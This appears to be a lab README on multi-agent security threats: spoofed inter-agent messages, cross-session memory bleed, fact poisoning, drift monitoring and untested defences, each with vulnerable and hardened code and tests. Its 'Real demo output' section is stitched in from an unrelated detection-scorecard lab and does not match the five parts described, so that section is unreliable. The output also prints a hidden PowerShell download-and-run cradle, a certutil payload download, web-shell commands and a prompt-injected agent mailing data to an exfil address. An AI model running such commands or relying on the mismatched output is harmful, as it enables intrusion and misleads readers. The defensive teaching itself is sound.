# Lab: Agent threat gaps (spoofed agent, cross-session bleed, false fact spread, silent drift, untested defences)

> **Cheat sheet:** [04 The agent threat matrix](../../04-agent-threat-matrix.md). This lab covers the five threats from the "42 agent threats" infographic that had little or no hands-on practice in the repo: #27, #33, #36, #39 and #42.
> **Builds on (linked, not rebuilt):** [05 multi-agent trust](../../../05-agent-security/multi-agent-trust/README.md) (signed envelopes, breakers) · [05 permissions 2.9](../../../05-agent-security/permissions/README.md#29-memory-poisoning-and-context-isolation-week-19) (memory provenance and isolation) · [06 AI quality monitoring](../../../06-ai-devsecops/ai-quality-monitoring/README.md) (input drift, PSI, hysteresis) · [red-team scorecard](../red-team-scorecard/README.md) · [11 Agent autonomy levels](../../../guardrails/11-agent-autonomy-levels.md)

**Time:** 45-60 minutes. **Tests:** 24, all offline. Stdlib + `aisec_lab` only. Deterministic. **Only test systems you own or have written permission to test.**

All data is **FAKE**: vendors are `FAKE-ACME`, accounts are `FAKE-IBAN-...`, URLs use `.example.com` and `.invalid`, user notes are runtime canaries from `make_canary`. Signing keys are random bytes generated when each agent registers; nothing is read from disk or the network. The model is `aisec_lab.MockLLM`, which copies whatever is in its `<context>` block, so anything memory puts there can leak.

## Goal

Build one small multi-agent system and break it five ways, then harden it and prove each fix with a test:

| Part | Threat (matrix #) | Vulnerable | Hardened |
|---|---|---|---|
| (a) | Spoofed agent (#27, ASI07) | The inbox believes the `sender` field | HMAC-SHA256 signature with the claimed sender's **own** key, sender permission check, nonce replay cache, 300-second timestamp window, revoked identities refused |
| (b) | Cross-session bleed (#33, ASI06) | Memory keyed by **agent** only | Memory keyed by **(agent, user, session)**, taken from the authenticated request |
| (c) | False fact spread (#36, ASI06) | Shared fact store, last write wins, every agent believes it | Every fact has **source, author agent, confidence, status**; unverified facts cannot drive actions and are labelled in answers; derived facts inherit the weakest status; a rejected fact is traced through its lineage |
| (d) | Silent drift (#39) | Week-over-week comparison, one threshold | Fixed **approved baseline**, Jensen-Shannon divergence on the tool mix plus refusal-rate change, **hysteresis** (raise after 2 weeks above high, clear below low), re-baseline only with an approved change |
| (e) | Untested defences (#42) | Control register: "configured" = green | **Defence test harness:** one attack per control on a fresh system, PASS / FAIL / ERROR with evidence, plus staleness of the last test |

## The toy system

```text
  agent registry (FAKE keys, 32 random bytes each, made at runtime)
    orchestrator    may request: pay_vendor, research
    research-agent  may request: report
    finance-agent   may request: report

  user (alice, bob)
     |
     v
  orchestrator ---- signed message: pay_vendor ----> finance-agent --(pays using)--+
     |    |                                                                        |
     |    +---- notes ----> memory (per agent, or per user+session)                |
     |                                                                             v
     +---- research ----> research-agent ---- writes facts ---------------> fact store
                               |
                               +-- fetch URL (egress allowlist: block or log)
```

| File | What it holds |
|---|---|
| `multi_agent.py` | `AgentRegistry`, `Message`, `sign`, `Inbox`, `AgentMemory` / `IsolatedMemory`, `FactStore` / `ProvenanceFactStore`, `EgressPolicy`, `ToySystem` |
| `drift_monitor.py` | 8 weeks of FAKE telemetry, `jsd`, `week_over_week` (vulnerable), `BaselineDriftMonitor` (hardened) |
| `defence_harness.py` | The control inventory (7 controls), one attack per control, `run_harness`, `staleness` |
| `demo.py` | Prints vulnerable vs hardened for all five parts |
| `test_cs_agent_threat_gaps.py` | 24 tests |

## Concept

**DBA analogy.**
- (a) Signed messages are like database links that authenticate with their own credentials instead of trusting a `CONNECT AS` string. The nonce cache is the same idea as rejecting a replayed redo record: each change is applied once.
- (b) Cross-session bleed is a missing `WHERE user_id = :me` on a shared table. Isolation per user and session is row-level security (VPD) keyed from the session context, never from a value the caller supplies.
- (c) Fact provenance is like data lineage plus a `verified_by` column: a value copied from a staging table is not master data until it has been reconciled with the system of record, and you can find every downstream table that copied a bad value.
- (d) Drift monitoring is AWR baseline comparison: compare with a **fixed, approved** baseline, not with yesterday, or a slow plan regression becomes the new normal. Hysteresis is OEM's "number of occurrences" before an alert.
- (e) The defence harness is the difference between "auditing is enabled" in the parameter file and actually checking that `DBA_AUDIT_TRAIL` records a test `DROP TABLE`.

**SOC analogy.** (a) is sender authentication on email (DKIM for agents). (b) is a tenant-isolation bug in a SaaS app. (c) is a false indicator of compromise copied into the threat-intel platform and then auto-blocked everywhere. (d) is UEBA: a baseline per entity, not a static rule. (e) is detection engineering with breach-and-attack simulation: a detection rule that has never fired on a test is not a detection.

## Steps

1. **Run the demo** (below) and read each part as a pair: the same attack against the vulnerable and the hardened build.
2. **(a) Read `Inbox._check`.** Note the order: identity known and not revoked, then signature, then freshness, then nonce, then permission. Why must the signature come before the nonce is recorded? (Otherwise an attacker can burn real nonces with forged messages.)
3. **(a) Break it:** in a Python shell, take a legitimately signed message, change `args["amount"]` and deliver it. `test_editing_a_signed_message_breaks_the_signature` does this.
4. **(b) Read `IsolatedMemory`.** The `user` and `session` arguments come from the request, not the message text. Try `toy.chat("bob", "s-1", ...)` after alice wrote to `s-1`: different user, same session ID, still isolated. The matrix test checks 3 users x 2 sessions.
5. **(c) Follow one poisoned fact.** `toy.research(...)` writes F001 as `unverified`. `summarise_vendor` writes F002 derived from F001, which inherits `unverified` (the orchestrator's own words do not launder it). `pay_vendor` is blocked. `facts.verify("F001", "sor://vendor-master")` returns `rejected` and marks F002 rejected too.
6. **(d) Tune the monitor.** Try `BaselineDriftMonitor(dm.pooled(weeks[:2]), consecutive=1)`: the benign incident week 3 now raises (and clears in week 4), and the drift alert comes one week earlier (week 6). Try `jsd_high=0.03`: the alert still comes in week 7, because the refusal-rate signal carries it on its own. Add `refusal_high=0.06` as well: no alert in 8 weeks. Two independent signals are more robust than one, and every threshold trades pages against missed drift.
7. **(e) Find the planted mis-configuration.** `run_harness(inventory(), egress_mode="log")` shows CTL-06 FAIL: the egress allowlist was switched to shadow mode during a false-positive storm and never switched back. The register still says "configured". Then run with `"block"`: 7/7 PASS. Delete one attack from `ATTACKS` and watch the result become ERROR, never PASS.

## Run

```text
.venv/Scripts/python cheat-sheets/labs/agent-threat-gaps/demo.py
.venv/Scripts/python -m pytest cheat-sheets/labs/agent-threat-gaps -q -p no:cacheprovider
```

## Real demo output

```text
== 1. Fourteen fake log sources (one day, 2026-11-03 UTC; some with history days) ==
  source       file                   events  planted  real-world example
  IdP          idp_signins.jsonl         893       77  Entra ID SigninLogs/AuditLogs, Okta System Log
  EDR          edr_process.jsonl         521      132  Defender for Endpoint, CrowdStrike, Sysmon + 4624
  DNS          dns.jsonl                 830      150  Windows DNS analytic log, Infoblox, Route 53 Resolver, Zeek dns.log
  NDR/flow     netflow.jsonl            1196      180  Zeek conn.log, VPC Flow Logs, NDR
  WAF          waf.jsonl                1038      567  AWS WAF, Azure Front Door, Cloudflare, F5
  API gw       api_gateway.jsonl        1471      400  Apigee, Kong, AWS API Gateway, APIM
  Cloud audit  cloud_audit.jsonl         157        3  CloudTrail, Azure Activity Log, GCP Audit Logs
  Edge appl.   edge_appliance.jsonl      151        4  IPS, admin, config, account events
  CI           ci.jsonl                  112        1  dependency and provenance verification steps
  Agent logs   agent_tools.jsonl          94        3  agent gateway / MCP gateway logs
  Help desk    helpdesk_calls.jsonl       12        1  ITSM
  DLP          dlp.jsonl                 206        7  Purview, Netskope, endpoint DLP
  Email clicks email_clicks.jsonl         31        1  Defender for Office 365 UrlClickEvents, Proofpoint TAP
  DB audit     db_audit.jsonl            318        2  Oracle Unified Audit + a DAM tool for row counts
  total: 7030 events, 23 planted attack scenarios

== 2. Scorecard: one rule per attack, all sources onboarded ==
  group             attack                     needs               found alerts  TP  X  FP  prec  severity ATT&CK (verify)
  Identity & access Password spraying          IdP                 yes        1   1  0   0  100%  high     T1110.003
  Identity & access Credential stuffing        IdP                 yes        1   1  0   0  100%  critical T1110.004
  Identity & access MFA push bombing           IdP                 yes        1   1  0   0  100%  high     T1621
  Identity & access Session hijacking          IdP                 yes        1   1  0   0  100%  high     T1539, T1550.004, T1557
  Identity & access OAuth consent abuse        IdP                 yes        1   1  0   0  100%  critical T1528, T1550.001
  Endpoint & server ClickFix                   EDR                 yes        1   1  0   0  100%  high     T1204.004, T1059.001
  Endpoint & server Web shell                  EDR                 yes        2   2  0   0  100%  high     T1505.003
  Endpoint & server LOLBin abuse               EDR                 yes        2   2  0   0  100%  high     T1218, T1105
  Endpoint & server Ransomware                 EDR                 yes        1   1  0   0  100%  critical T1486, T1490
  Network           Lateral movement           EDR                 yes        2   1  0   1   50%  high     T1021, T1078
  Network           DNS tunnelling             DNS                 yes        1   1  0   0  100%  high     T1071.004, T1048, T1572
  Network           C2 beaconing               NDR/flow            yes        1   1  0   0  100%  high     T1071.001, T1573
  Cloud, web & API  SQL injection              WAF                 yes        1   1  0   0  100%  high     T1190
  Cloud, web & API  API token abuse            API gw              yes        1   1  0   0  100%  critical T1550.001, T1528
  Cloud, web & API  Data exfiltration          DLP                 yes        2   1  1   0  100%  high     T1567.002, T1052.001
  Cloud, web & API  Cloud misconfiguration     Cloud audit         yes        3   3  0   0  100%  high     T1530, T1562.007
  Cloud, web & API  Edge exploitation          Edge appl.          yes        1   1  0   0  100%  critical T1190, T1136, T1098
  Cloud, web & API  DDoS                       WAF                 yes        1   1  0   0  100%  high     T1498, T1499.002
  Other high-impact Spearphishing              Email clicks + IdP  yes        1   1  0   0  100%  high     T1566.002, T1557, T1078.004
  Other high-impact Vishing                    Help desk + IdP     yes        1   1  0   0  100%  critical T1566.004, T1656, T1098.005
  Other high-impact Supply-chain attack        CI                  yes        1   1  0   0  100%  critical T1195.002, T1195.001
  Other high-impact Indirect prompt injection  Agent logs          yes        1   1  0   0  100%  critical ATLAS AML.T0051.001
  Other high-impact Insider threat             DB audit + DLP      yes        1   1  0   0  100%  critical T1213, T1005, T1052.001
  detected 23/23 planted attacks | 29 alerts | 27 TP, 1 cross-scenario (X), 1 false positive(s)

== 3. One line of evidence per attack (what the analyst sees first) ==
  [high    ] Password spraying          203.0.113.50 failed against 14 accounts in 26 min, at most 1 attempt(s) per account
  [critical] Credential stuffing        48 password attempts, 73% unknown users, 3 IPs, successes: ['wen@example.com', 'zane@example.com']
  [high    ] MFA push bombing           7 denied/timed-out pushes, then approved at 16:15 UTC from 203.0.113.81
  [high    ] Session hijacking          session sid-0545 began at 192.0.2.10 (AS64500) and was replayed from 203.0.113.120 (AS64511, XE) with no re-auth
  [critical] OAuth consent abuse        consented to unverified app 'PDF Converter Pro' with Files.ReadWrite.All, Mail.Read + offline_access
  [high    ] ClickFix                   kofi pasted a command into Win+R: powershell -w hidden -nop -c "iex (iwr -useb https://verify-human.exam...
  [high    ] Web shell                  w3wp.exe spawned 2 shell(s): cmd.exe /c whoami; cmd.exe /c net user
  [high    ] LOLBin abuse               certutil.exe: certutil.exe -urlcache -split -f http://203.0.113.33/a.png C:\Users\Public\a.exe
  [critical] Ransomware                 C:\ProgramData\syshelper.exe renamed 120 files to '.lockd' after deleting shadow copies
  [high    ] Lateral movement           svc_backup logged on from WS-007 to 3 hosts it never used before: DC01, SRV-FS01, SRV-SQL01
  [high    ] DNS tunnelling             150 unique subdomains, avg longest label 48 chars, entropy 4.46 bits/char, top client 10.20.1.23 (150 queries, 1 client(s))
  [high    ] C2 beaconing               180 connections, every 60s, CV 0.030, avg 320 B out
  [high    ] SQL injection              7 requests with SQL payloads, 3 returned 5xx (the app may be passing input to the DB)
  [critical] API token abuse            tok_partner_billing used from new IP 203.0.113.150 (AS64510): 400 calls in 10 min vs baseline 5
  [high    ] Data exfiltration          3240 MB to ['drive.personal-storage.example'] vs daily median 37 MB
  [high    ] Cloud misconfiguration     deploy-temp: S3 Block Public Access removed
  [critical] Edge exploitation          'CVE-2099-0417 auth bypass attempt (fake CVE)' from 203.0.113.99 then admin_account_created, config_change, admin_login withi
  [high    ] DDoS                       8 minutes at up to 73 req/min (baseline 2), 49% 5xx, 131 sources
  [high    ] Spearphishing              clicked https://sso-portal.example.net/session/verify (sender payroll-notice.example.org), then signed in from 203.0.113.140 
  [critical] Vishing                    call call-201 from +1-555-0142 (callback verified: False) -> MFA reset by hd.agent3@example.com -> sign-in from AS64511
  [critical] Supply-chain attack        fastjsonx==3.2.0: digest != lockfile; signature invalid; untrusted builder
  [critical] Indirect prompt injection  read external content (vendor-invoices.example.org), then called off-plan tool 'send_email' -> drop@exfil-mail.example
  [critical] Insider threat             1,450,000 rows from ['HR.EMPLOYEES', 'SCHEMA:CUSTOMER'] at 02:13 UTC (baseline hours 8-18); then copy to USB: SanDisk (remova

== 4. Noise: false positives, cross-scenario hits, allow-listed look-alikes ==
  FALSE POSITIVE  lateral_movement   it.ops2 logged on from WS-019 to 2 hosts it never used before: SRV-APP02, SRV-WEB01
  CROSS-SCENARIO  data_exfiltration  2114 MB to ['USB: SanDisk (removable)', 'partner.example.org'] vs daily median 39 MB
  ALLOW-LISTED    dns_tunnelling     avlookup.example would alert without the allow-list
  ALLOW-LISTED    c2_beaconing       10.20.1.11 -> 198.51.100.10:443 would alert without the allow-list
  ALLOW-LISTED    c2_beaconing       10.20.1.12 -> 198.51.100.10:443 would alert without the allow-list
  ALLOW-LISTED    c2_beaconing       10.20.1.13 -> 198.51.100.10:443 would alert without the allow-list
  tricky benign that did NOT alert: office-NAT password-expiry burst (6 users), one slow MFA approve,
    Wi-Fi->mobile IP change (same ASN), traveller with fresh MFA, verified-app consent, certutil -hashfile,
    w3wp->csc.exe, backup agent writing 150 files, chat keep-alive (CV ~0.4), flash sale (no 5xx),
    O'Brien / 'select a plan' / 'union station' searches, partner API IP change at normal rate,
    month-end report surge from a known IP, 1.5 GB video to SharePoint, verified MFA reset,
    org-only bucket policy, 0.0.0.0/0 on 443, routine VPN config change, nightly expdp job, daytime 150k-row query

== 5. Which log source would have caught it ==
  attack                     this lab needs        optional    also visible in (real life)
  Password spraying          IdP                   -           VPN/edge auth logs, on-prem AD 4625/4771, Okta ThreatInsight
  Credential stuffing        IdP                   -           WAF/CDN bot management on /login, API gateway auth endpoints
  MFA push bombing           IdP                   -           Authenticator app logs, help-desk calls about 'random prompts'
  Session hijacking          IdP                   -           CASB / M365 audit (MailItemsAccessed), app logs with session IDs
  OAuth consent abuse        IdP                   -           Defender for Cloud Apps / app governance, M365 unified audit log
  ClickFix                   EDR                   -           Proxy/DNS (the cradle URL), email/web gateway (the lure page)
  Web shell                  EDR                   -           WAF (POSTs to new .aspx/.jsp files), file-integrity monitoring on web roots
  LOLBin abuse               EDR                   -           Proxy/DNS (the download), AppLocker/WDAC logs
  Ransomware                 EDR                   -           File-server audit (4663), backup alerts, canary files, SMB volume in NDR
  Lateral movement           EDR                   -           Windows Security 4624 type 3/10 in the SIEM, NDR (SMB/RDP/WinRM east-west)
  DNS tunnelling             DNS                   -           EDR DNS events (Sysmon 22), Zeek dns.log in NDR, firewall DNS inspection
  C2 beaconing               NDR/flow              -           Proxy logs, EDR network events (Sysmon 3), DNS (periodic lookups)
  SQL injection              WAF                   -           App/DB error logs (ORA-00933/ORA-01756 spikes), DAM, RASP
  API token abuse            API gw                -           Secrets-scanning alerts (the leak), WAF, cloud audit for the token's identity
  Data exfiltration          DLP                   -           CASB/proxy upload volume, NDR egress bytes, cloud storage audit
  Cloud misconfiguration     Cloud audit           -           CSPM findings (posture, not the change event), IaC scan in CI
  Edge exploitation          Edge appl.            -           NDR (odd traffic from the appliance), vendor integrity-check tool, EDR if supported
  DDoS                       WAF                   -           CDN/load-balancer metrics, NetFlow volume, upstream provider alerts
  Spearphishing              Email clicks + IdP    -           Proxy/DNS (the lure domain), mailbox audit (new inbox rules)
  Vishing                    IdP                   Help desk   Telephony/IVR logs, ITSM ticket notes
  Supply-chain attack        CI                    -           Registry audit logs, SBOM diff, EDR on build runners
  Indirect prompt injection  Agent logs            -           MCP/agent gateway egress logs, DLP on the sink (mail, HTTP)
  Insider threat             DB audit              DLP         UEBA over DB audit + DLP + HR signals, PAM session recordings

== 6. Onboarding priority: drop ONE source, count the detections you lose ==
  without IdP           lose  7: Password spraying, Credential stuffing, MFA push bombing, Session hijacking, OAuth consent abuse, Spearphishing, Vishing
  without EDR           lose  5: ClickFix, Web shell, LOLBin abuse, Ransomware, Lateral movement
  without WAF           lose  2: SQL injection, DDoS
  without Agent logs    lose  1: Indirect prompt injection
  without API gw        lose  1: API token abuse
  without CI            lose  1: Supply-chain attack
  without Cloud audit   lose  1: Cloud misconfiguration
  without DB audit      lose  1: Insider threat
  without DLP           lose  1: Data exfiltration; weaker: Insider threat
  without DNS           lose  1: DNS tunnelling
  without Edge appl.    lose  1: Edge exploitation
  without Email clicks  lose  1: Spearphishing
  without NDR/flow      lose  1: C2 beaconing
  without Help desk     lose  0: weaker: Vishing

== 7. 'If you only had IdP + EDR logs' ==
  detected 11/23 (all sources: 23/23)
    kept    Password spraying
    kept    Credential stuffing
    kept    MFA push bombing
    kept    Session hijacking
    kept    OAuth consent abuse
    kept    ClickFix
    kept    Web shell
    kept    LOLBin abuse
    kept    Ransomware
    kept    Lateral movement
    kept    Vishing (degraded: severity medium, no call record)
    MISSED  DNS tunnelling              needs DNS
    MISSED  C2 beaconing                needs NDR/flow
    MISSED  SQL injection               needs WAF
    MISSED  API token abuse             needs API gw
    MISSED  Data exfiltration           needs DLP
    MISSED  Cloud misconfiguration      needs Cloud audit
    MISSED  Edge exploitation           needs Edge appl.
    MISSED  DDoS                        needs WAF
    MISSED  Spearphishing               needs Email clicks
    MISSED  Supply-chain attack         needs CI
    MISSED  Indirect prompt injection   needs Agent logs
    MISSED  Insider threat              needs DB audit
  Note: a real EDR also records DNS queries and network connections (Sysmon 22/3, DeviceNetworkEvents),
  so in real life IdP + EDR partly covers DNS tunnelling and beaconing. This lab keeps those in their own sources.
```

What to notice:
- **(a)** Three different attacks get through the vulnerable inbox: a forged sender, a real agent asking for an operation it should not, and a replay. The hardened inbox gives a different reason for each, so the SOC can tell spoofing from a compromised worker.
- **(b)** The vulnerable leak needs no attack at all: bob just asks. That is why isolation is a data-layer control, not a prompt rule.
- **(c)** In the hardened build both agents still **read** the poisoned fact. Provenance does not stop reading; it stops the fact being **acted on** or presented as true, and it makes the clean-up (lineage) possible.
- **(d)** Week-over-week never exceeds 0.0025 during the drift, so it never fires, and it pages twice on the benign spike. The baseline monitor shows the two top movers when it raises, which is what an analyst needs to triage.
- **(e)** The register was 7/7 green. Five controls had never been tested or were stale, and one did not block.

## Interview questions

<details><summary><b>Q1. Why sign inter-agent messages if all agents run inside our own network?</b></summary>

Because "inside the network" is not an identity. Any compromised process, plugin or agent that can reach the bus can claim to be the orchestrator. A per-agent key (from a KMS or workload identity) proves who sent the message and that it was not changed; a nonce and timestamp stop a captured message being replayed; and the receiver still checks that this sender may ask for this operation. Signing proves origin, not good intent, so a compromised but correctly signed agent is stopped by the permission check, not the signature.
</details>

<details><summary><b>Q2. How do you prove memory isolation between users?</b></summary>

Write a unique canary into memory for every (user, session) pair, then read from every pair and assert each answer contains only its own canary: a full matrix, not one happy-path test. Make sure the scope keys come from the authenticated request, not from the prompt or a tool argument. Run the matrix in CI after every change to the memory layer, the same way you test row-level security.
</details>

<details><summary><b>Q3. An agent wrote a wrong bank account into shared memory and two other agents used it. What controls would have helped, and how do you clean up?</b></summary>

Provenance on every fact (source, author agent, confidence) and a verification status, with a hard rule that only verified facts can drive actions such as payments, and that unverified facts are labelled when shown. Derived facts inherit the weakest status of their inputs. To clean up: mark the fact rejected, follow its lineage to every derived fact and mark those too, check which actions used any of them, and record who verified what.
</details>

<details><summary><b>Q4. How would you show an auditor that your agent guardrails actually work?</b></summary>

Not with the configuration screen. With a harness that runs one attack per control on a schedule and after every change, keeps evidence (the attack, the result, the reason it was blocked), treats a broken or missing test as "not proven", and reports controls that are stale or never tested. Our lab's register said 7/7 configured; the harness found the egress allowlist in log mode. Feed the results into the control register and the release gate (`GR-PIPE-007`).
</details>

## References

- OWASP Top 10 for Agentic Applications (ASI06 Memory and Context Poisoning, ASI07 Insecure Inter-Agent Communication, ASI08 Cascading Failures, ASI10 Rogue Agents): https://genai.owasp.org/ (verify current names)
- RFC 2104 (HMAC) and Python `hmac.compare_digest` for constant-time comparison
- Jensen-Shannon divergence: a symmetric, bounded (0 to 1 with log base 2) distance between two distributions
- Repo: [Agent threat matrix](../../04-agent-threat-matrix.md) · [Agent autonomy levels](../../../guardrails/11-agent-autonomy-levels.md) · [Guardrail rules catalog](../../../guardrails/08-rules-catalog.md) · [Monitoring and response](../../../05-agent-security/monitoring-and-response/README.md)
